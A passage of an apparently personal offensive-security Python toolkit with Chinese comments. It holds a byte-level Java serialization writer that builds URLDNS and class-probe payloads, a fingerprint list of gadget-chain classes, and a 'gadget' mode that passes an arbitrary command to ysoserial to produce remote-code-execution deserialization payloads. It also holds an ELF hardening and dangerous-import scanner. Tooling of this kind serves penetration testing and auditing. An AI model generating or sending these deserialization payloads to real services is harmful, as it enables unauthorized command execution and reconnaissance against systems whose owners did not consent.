        self.u1(0x74); self.utf(s); self.handle(("str", s))
    def _ref(self, h):
        self.u1(0x71); self.u4(h)
    def typestr(self, s):
        """字段类型串：去重——重复出现写 TC_REFERENCE"""
        if ("str", s) in self.h: self._ref(self.h[("str", s)])
        else: self.string(s)
    def classdesc(self, name, suid, flags, fields=()):
        """写完整 classdesc（super=NULL）；handle 先于字段内类型串分配。fields：(typecode, 名[, 类型串])"""
        k = ("desc", name)
        self.handle(k)
        self.u1(0x72); self.utf(name); self.u8(suid); self.u1(flags); self.u2(len(fields))
        for f in fields:
            self.u1(ord(f[0])); self.utf(f[1])
            if len(f) > 2: self.typestr(f[2])
        self.u1(0x78)  # ENDBLOCK
        self.u1(0x70)  # super = NULL
        self.written.add(k)
        return k
    def object(self, name, suid, flags, fields=()):
        """TC_OBJECT + desc（首现全量/再 现 TC_REFERENCE）+ 登记 obj handle"""
        self.u1(0x73)
        k = ("desc", name)
        if k in self.written: self._ref(self.h[k])
        else: self.classdesc(name, suid, flags, fields)
        return self.handle(("obj", len(self.b)))

def gen_urldns(host, path="/", proto="http"):
    """URLDNS：HashMap<URL,String>，readObject 时 URL.hashCode 触发 DNS 解析（字节级对齐 JDK 参考流）"""
    w = _SerW()
    w.object("java.util.HashMap", 0x0507DAC1C31660D1, 0x03,
             [("F", "loadFactor"), ("I", "threshold")])
    w.b += struct.pack(">f", 0.75)                 # loadFactor
    w.u4(12)                                        # threshold（默认容量 16）
    w.u1(0x77); w.u1(8); w.u4(16); w.u4(1)          # blockdata: capacity 16 + size 1
    w.object("java.net.URL", 0x962537361AFCE472, 0x03, [
        ("I", "hashCode"), ("I", "port"),
        ("L", "authority", "Ljava/lang/String;"), ("L", "file", "Ljava/lang/String;"),
        ("L", "host", "Ljava/lang/String;"), ("L", "protocol", "Ljava/lang/String;"),
        ("L", "ref", "Ljava/lang/String;")])
    w.u4(-1)                                        # hashCode 未解析（触发点）
    w.u4(-1)                                        # port = -1
    w.string(host)                                  # authority
    w.string(path)                                  # file
    w._ref(w.h[("str", host)])                      # host 与 authority 同对象 → 引用
    w.string(proto)                                 # protocol
    w.u1(0x70)                                      # ref = NULL
    w.u1(0x78)                                      # URL writeObject ENDBLOCK
    w.string("x")                                   # HashMap value
    w.u1(0x78)                                      # HashMap writeObject ENDBLOCK
    return bytes(w.b)

def gen_probe(cls, suid=0):
    """class-present 探针：缺类 → CNFE；在而 suid 不符 → InvalidClassException（消息泄漏本地 suid）；全符 → 静默成功"""
    w = _SerW()
    w.object(cls, suid, 0x02, ())                   # SC_SERIALIZABLE，0 字段
    return bytes(w.b)

# gadget 依赖指纹探针表（tag, 全限定类名）
PROBE_CLASSES = [
    ("cc3", "org.apache.commons.collections.Transformer"),
    ("cc3-invoker", "org.apache.commons.collections.functors.InvokerTransformer"),
    ("cc3-lazymap", "org.apache.commons.collections.map.LazyMap"),
    ("cc3-tiedmap", "org.apache.commons.collections.keyvalue.TiedMapEntry"),
    ("cc4", "org.apache.commons.collections4.Transformer"),
    ("cc4-invoker", "org.apache.commons.collections4.functors.InvokerTransformer"),
    ("cc4-tiedmap", "org.apache.commons.collections4.keyvalue.TiedMapEntry"),
    ("beanutils", "org.apache.commons.beanutils.BeanComparator"),
    ("jdk-templates", "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl"),
    ("jdk-bave", "javax.management.BadAttributeValueExpException"),
    ("jdk-annotation", "sun.reflect.annotation.AnnotationInvocationHandler"),
    ("jdk-jmx", "javax.management.MBeanServerInvocationHandler"),
    ("spring-core", "org.springframework.core.SerializableTypeWrapper"),
    ("spring-beans", "org.springframework.beans.factory.ObjectFactory"),
    ("groovy", "groovy.lang.Closure"),
    ("c3p0", "com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase"),
    ("fastjson", "com.alibaba.fastjson.JSON"),
    ("jackson", "com.fasterxml.jackson.databind.ObjectMapper"),
    ("hessian", "com.caucho.hessian.io.Hessian2Input"),
    ("snappy", "org.iq80.snappy.SnappyInputStream"),
]

def deser_gen(args):
    """用法：deser_gen urldns <host> | probe <类名> [--suid 0x..] | probes | gadget <名> <命令> [--b64|--hex]
    gadget：透传 ysoserial（本机新 JDK 生成需 add-opens；CC1/3/5 等在 JDK8 生成最稳）"""
    if not args or args[0] not in ("urldns", "probe", "probes", "gadget"):
        sys.exit("用法: deser_gen urldns <host> | probe <class> [--suid 0x..] | probes | gadget <G> <cmd> [--b64|--hex]")
    mode = args[0]
    b64only, hexonly = "--b64" in args, "--hex" in args
    def emit(tag, blob):
        if not hexonly: print(f"{tag} b64: {base64.b64encode(blob).decode()}")
        if not b64only: print(f"{tag} hex: {blob.hex()}")
    if mode == "urldns":
        emit("urldns", gen_urldns(args[1]))
    elif mode == "probe":
        suid = 0
        if "--suid" in args: suid = int(args[args.index("--suid") + 1], 0)
        emit(f"probe[{args[1]}]", gen_probe(args[1], suid))
    elif mode == "gadget":
        YSO = os.path.expanduser("~/lrn/ai/tools/ysoserial-all.jar")
        r = subprocess.run(["java", "--add-opens", "java.base/java.util=ALL-UNNAMED",
                            "-jar", YSO, args[1], " ".join(a for a in args[2:]
                            if a not in ("--b64", "--hex"))],
                           capture_output=True, timeout=60)
        if r.returncode or not r.stdout.startswith(b"\xac\xed\x00\x05"):
            sys.exit(f"[!] ysoserial 生成失败: {r.stderr.decode(errors='replace')[:300]}")
        emit(f"gadget[{args[1]}]", r.stdout)
    else:
        for tag, cls in PROBE_CLASSES:
            print(f"== {tag}  {cls}")
            emit(tag, gen_probe(cls))

# ── P4 dec_elf：ELF 静态体检（纯 struct 解析）+ 危险导入 + r2 交叉引用 + SUID 辅助 ──
ELF_DANGER = {
    "system": "[High·CWE-78] system 命令执行面", "popen": "[High·CWE-78] popen 命令执行面",
    "execl": "[High·CWE-78] execl 命令执行", "execlp": "[High·CWE-78] execlp 命令执行",
    "execle": "[High·CWE-78] execle 命令执行", "execv": "[High·CWE-78] execv 命令执行",
    "execve": "[High·CWE-78] execve 命令执行", "execvp": "[High·CWE-78] execvp 命令执行",
    "fork": "[Low·CWE-829] fork 子进程面", "vfork": "[Low·CWE-829] vfork 子进程面",
    "dlopen": "[High·CWE-427] dlopen 动态加载（so 劫持面）", "dlsym": "[Medium·CWE-427] dlsym 符号解析（注入面）",
    "strcpy": "[High·CWE-120] strcpy 无界拷贝", "strcat": "[High·CWE-120] strcat 无界拼接",
    "stpcpy": "[High·CWE-120] stpcpy 无界拷贝",
    "sprintf": "[High·CWE-120] sprintf 格式串/无界写", "vsprintf": "[High·CWE-120] vsprintf 无界写",
    "gets": "[High·CWE-120] gets 无界读", "scanf": "[Medium·CWE-120] scanf 族无界读",
    "sscanf": "[Medium·CWE-120] sscanf 无界读",
    "setuid": "[High·CWE-269] setuid 提权原语", "setgid": "[High·CWE-269] setgid 提权原语",
    "seteuid": "[High·CWE-269] seteuid 提权原语",
    "setresuid": "[High·CWE-269] setresuid 提权原语",
    "chmod": "[Medium·CWE-269] chmod 权限改写", "chown": "[Medium·CWE-269] chown 属主改写",
    "ptrace": "[Medium·CWE-1269] ptrace 反调试/注入面",
    "mmap": "[Low·CWE-120] mmap（复核 PROT_EXEC）", "mprotect": "[Low·CWE-120] mprotect（复核 RWX 改写）",
}
ELF_URL = re.compile(r'https?://[\w./:?=&%#-]{6,}')
ELF_IP = re.compile(r'\b(?:\d{1,3}\.){3}\d{1,3}(?::\d{2,5})?\b')
PT_DYNAMIC, PT_INTERP, PT_GNU_STACK, PT_GNU_RELRO = 2, 3, 0x6474E551, 0x6474E552

def _elf_loads(phs, is64):
    """PT_LOAD [(vaddr, offset, filesz)]，供动态段 vaddr→文件偏移换算"""
    return [(p[3], p[2], p[5]) if is64 else (p[2], p[1], p[4]) for p in phs if p[0] == 1]

def dec_elf(args):
    """用法：dec_elf <elf> [--xref] [--rag]；加固体检+危险导入+字符串侦察，SUID/能力位自动叠加"""
    target, xref, rag = args[0], "--xref" in args, "--rag" in args
    data = open(target, "rb").read()
    if data[:4] != b"\x7fELF":
        sys.exit(f"[!] 非 ELF: {target}")
    E = "<" if data[5] == 1 else ">"
    is64 = data[4] == 2
    tail = struct.unpack_from(E + ("HHIQQQIHHHHHH" if is64 else "HHIIIIIHHHHHH"), data, 16)
    e_type, e_machine, e_entry, e_phoff, e_shoff, e_phnum, e_shnum = (
        tail[0], tail[1], tail[3], tail[4], tail[5], tail[9], tail[11])
    phs = [struct.unpack_from(E + ("IIQQQQQQ" if is64 else "IIIIIIII"), data,
                              e_phoff + i * (56 if is64 else 32)) for i in range(e_phnum)]
    fi = 1 if is64 else 6                      # p_flags 下标（段表布局 64/32 不同）
    has_interp = any(p[0] == PT_INTERP for p in phs)
    gstack = next((p for p in phs if p[0] == PT_GNU_STACK), None)
    nx_off = bool(gstack and gstack[fi] & 1)
    relro = any(p[0] == PT_GNU_RELRO for p in phs)

    # dynsym 导入表（UND+FUNC）：UNO——静态链接/剥段头时为空，r2 xref 兜底
    imports = []
    if e_shoff and e_shnum:
        shs = [struct.unpack_from(E + ("IIQQQQIIQQ" if is64 else "IIIIIIIIII"), data,
                                  e_shoff + i * (64 if is64 else 40)) for i in range(e_shnum)]
        for s in shs:
            if s[1] != 11: continue             # SHT_DYNSYM
            entsz = s[9] or (24 if is64 else 16)
            strs = shs[s[6]]                    # sh_link → .dynstr
            for j in range(s[5] // entsz):
                sym = struct.unpack_from(E + ("IBBHQQ" if is64 else "IIIBBH"), data,
                                         s[4] + j * entsz)
                info_i, shndx_i = (1, 3) if is64 else (3, 5)
                if sym[shndx_i] == 0 and sym[info_i] & 0xF == 2:
                    off = strs[4] + sym[0]
                    imports.append(data[off:data.index(b"\0", off)].decode("latin1"))

    # 动态段：DT_NEEDED/RPATH/BIND_NOW（vaddr 经 PT_LOAD 换算偏移）
    needed, rpath, bind_now = [], None, False
    dyn = next((p for p in phs if p[0] == PT_DYNAMIC), None)
    if dyn:
        off_i, sz_i = (2, 5) if is64 else (1, 4)
        d_off, d_sz = dyn[off_i], dyn[sz_i]
        entsz = 16 if is64 else 8
        tags = {}
        for k in range(d_sz // entsz):
            t, v = struct.unpack_from(E + ("qQ" if is64 else "ii"), data, d_off + k * entsz)
            if t == 0: break
            tags.setdefault(t, []).append(v)
        def v2o(va):
            for b, o, fs in _elf_loads(phs, is64):
                if b <= va < b + fs: return o + va - b
            return va
        def cstr(off):
            return data[off:data.index(b"\0", off)].decode("latin1")
        if 5 in tags:
            st_off = v2o(tags[5][0])
            needed = [cstr(st_off + v) for v in tags.get(1, [])]
            rp = tags.get(15, []) + tags.get(29, [])
            if rp: rpath = cstr(st_off + rp[0])
        bind_now = bool(tags.get(30, [0])[0] & 8) or bool(tags.get(0x6FFFFFFB, [0])[0] & 1)

    # 静态链接兜底：.dynsym 空 → r2 完整符号表（.symtab）供加固体检+危险匹配
    static, flg = not imports, {}
    if static:
        r = subprocess.run(["r2", "-q", "-2", "-c", "isj", target],
                           capture_output=True, text=True, timeout=300)
        try:
            for s2 in json.loads(r.stdout or "[]"):
                if s2.get("name"):
                    imports.append(s2["name"]); flg[s2["name"]] = s2.get("flagname") or s2["name"]
        except ValueError: pass

    danger_imp = sorted({(s, ELF_DANGER[s]) for s in imports if s in ELF_DANGER})
    canary = "__stack_chk_fail" in imports
    fortify = sorted(s for s in imports if s.endswith("_chk"))

    # r2 交叉引用：定位危险导入的调用点（caller 函数+地址）
    xrefs = []
    if xref and danger_imp:
        cmds = ";".join(f"echo ===X=== {s}; axt {flg.get(s, 'sym.imp.'+s)}" for s, _ in danger_imp)
        r = subprocess.run(["r2", "-q", "-2", "-c", f"aaa; {cmds}", target],
                           capture_output=True, text=True, timeout=300)
        cur = None
        for ln in r.stdout.splitlines():
            if ln.startswith("===X==="):
                cur = ln.split()[1]; continue
            m = re.match(r'(\S+)\s+(0x[0-9a-f]+)', ln.strip())
            if m and cur: xrefs.append((cur, m.group(1), m.group(2)))

    # 字符串侦察：URL/IP/高熵值（可打印 run，\0 天然分词）
    S, U, IPs = [], [], []
    for m in re.finditer(rb'[\x20-\x7e]{8,}', data):
        s = m.group().decode("latin1")
        at = hex(m.start())
        for u in ELF_URL.findall(s):
            U.append((at, u)); s = s.replace(u, " ")
        for ip in ELF_IP.findall(s):
            if all(int(o) < 256 for o in ip.split(":")[0].split(".")): IPs.append((at, ip))
        for w in s.split():                       # \0 run 内再按空白分词（整段 run 熵被稀释必漏）
            if len(w) < 80 and _looks_secret(None, w) and not w.startswith("_"):
                S.append((at, w))
    hits = {v: a for a, v in S}                # 同值保首个地址
    S = [(hits[x[3]], x[3]) for x in _dedup_entropy([(target, 0, "entropy", v) for v in hits])]

    # SUID/能力位叠加
    import pwd
    st = os.stat(target)
    suid = bool(st.st_mode & 0o4000)
    owner = pwd.getpwuid(st.st_uid).pw_name
    cap = ""
    if shutil.which("getcap"):
        cap = subprocess.run(["getcap", target], capture_output=True, text=True).stdout.strip()

    # 加固体检
    pie = "PIE（ASLR）" if (e_type == 3 and has_interp) else ("共享库" if e_type == 3 else "固定基址（no-PIE）")
    machines = {0x3E: "x86_64", 0x03: "i386", 0x28: "ARM", 0xB7: "AArch64", 0xF3: "RISC-V"}
    relro_v = "Full（RELRO+BIND_NOW）" if (relro and bind_now) else ("Partial" if relro else "无")
    name = os.path.basename(target)
    print(f"══ dec_elf 报告: {name} ══")
    print(f"  {machines.get(e_machine, hex(e_machine))} {'64' if is64 else '32'}位 "
          f"entry={hex(e_entry)} {len(data)//1024}KiB imports={len(imports)}")
    print(f"\n[加固体检]")
    print(f"  PIE: {pie}")
    print(f"  NX: {'关（GNU_STACK 可执行）' if nx_off else '开'}")
    print(f"  RELRO: {relro_v}")
    print(f"  Canary: {'有' if canary else '无（无栈保护）'}")
    print(f"  Fortify: {len(fortify)} 处 *_chk" + (f"（{', '.join(fortify[:5])}）" if fortify else ""))
    if suid or cap:
        print(f"\n[SUID/能力位]")
        if suid: print(f"  [High·CWE-269] SUID 位开（owner={owner}）" + ("+ setuid 导入 = 提权链原语齐" if "setuid" in imports else ""))
        if cap: print(f"  caps: {cap}")
    if needed:
        print(f"\n[依赖 so] {len(needed)} 个" + (f"；RUNPATH={rpath}（so 劫持面）" if rpath else ""))
        for n in needed[:15]: print(f"  {n}")
    print(f"\n[危险导入] {len(danger_imp)} 处" + ("（静态链接，符号表兜底）" if static else ""))
    for s, tag in danger_imp: print(f"  {s:12s}  {tag}")
    if xrefs:
        print(f"\n[交叉引用] {len(xrefs)} 个调用点（r2 aaa+axt）")
        for imp, fn, addr in xrefs[:40]: print(f"  {addr}  {fn}() → {imp}")
    print(f"\n[密钥/高熵串] {len(S)} 处")
    for a, v in S[:40]: print(f"  @{a}  {v[:70]}")
    print(f"\n[URL] {len(U)} 处")
    for a, u in U[:30]: print(f"  @{a}  {u}")
    print(f"\n[IP] {len(IPs)} 处")
    for a, ip in IPs[:20]: print(f"  @{a}  {ip}")
    rep = {"target": name, "arch": machines.get(e_machine), "bits": 64 if is64 else 32,
           "mitigations": {"pie": pie, "nx": not nx_off, "relro": relro_v,
                           "canary": canary, "fortify": fortify},
           "suid": suid, "owner": owner, "caps": cap,
           "needed": needed, "rpath": rpath,
           "danger_imports": danger_imp, "xrefs": xrefs,
           "secrets": S, "urls": U, "ips": IPs}
    repfile = f"/tmp/decelf_{name}.json"
    json.dump(rep, open(repfile, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    print(f"\n[+] 报告落盘 {repfile}")
    if "--sarif" in args:
        rs = [(t, t, f"{s} 导入", name, 1) for s, t in danger_imp]
        rs += [(ELF_DANGER.get(i2, i2), ELF_DANGER.get(i2, i2), f"调用点 {a} {f}()", name, 1)
               for i2, f, a in xrefs]
        if suid:
            t269 = ("[High·CWE-269] SUID+setuid 提权链原语齐" if "setuid" in imports
                    else "[Medium·CWE-269] SUID 位开")
            rs.append((t269, t269, f"owner={owner} caps={cap or '无'}", name, 1))
        rs += [("[High·CWE-798] 硬编码密钥", "[High·CWE-798] 硬编码密钥", v[:60], name, 1) for _, v in S]
        rs += [("[Low·CWE-200] 内网端点泄露", "[Low·CWE-200] 内网端点泄露", e, name, 1)
               for _, e in sorted(set(U + IPs))]
        _sarif_write(f"/tmp/decelf_{name}.sarif", rs)
        print(f"[+] SARIF 落盘 /tmp/decelf_{name}.sarif（{len(rs)} 条）")
    if rag:
        ragdir = os.path.join(RAG_SRC, "dec_elf", name)
        os.makedirs(ragdir, exist_ok=True)
        md = (f"# dec_elf {name}\n\n## 加固\n{pie} / NX {'off' if nx_off else 'on'} / "
              f"{relro_v} / canary={'y' if canary else 'n'}\n\n## 危险导入\n"
              + "\n".join(f"- {s}: {t}" for s, t in danger_imp)
              + "\n\n## 交叉引用\n" + "\n".join(f"- {a} {f}() → {i}" for i, f, a in xrefs)
              + "\n\n## 密钥\n" + "\n".join(f"- {v}" for _, v in S) + "\n")
        open(os.path.join(ragdir, "elf_report.md"), "w", encoding="utf-8").write(md)
        print(f"[+] RAG 出口：{ragdir}（下次 rag build 收录）")
    return rep

if __name__ == "__main__":
    if len(sys.argv) < 2 or sys.argv[1] in ("-h", "--help"):
        print(__doc__); sys.exit(0)
    cmd, rest = sys.argv[1], sys.argv[2:]
    table = {"dec_jar": dec_jar, "dec_pyc": dec_pyc, "dec_wxapkg": dec_wxapkg,
             "deser_gen": deser_gen, "dec_elf": dec_elf}
    if cmd not in table:
        sys.exit(f"[!] 未知子命令 {cmd}；已实现: {list(table)}")
    table[cmd](rest)
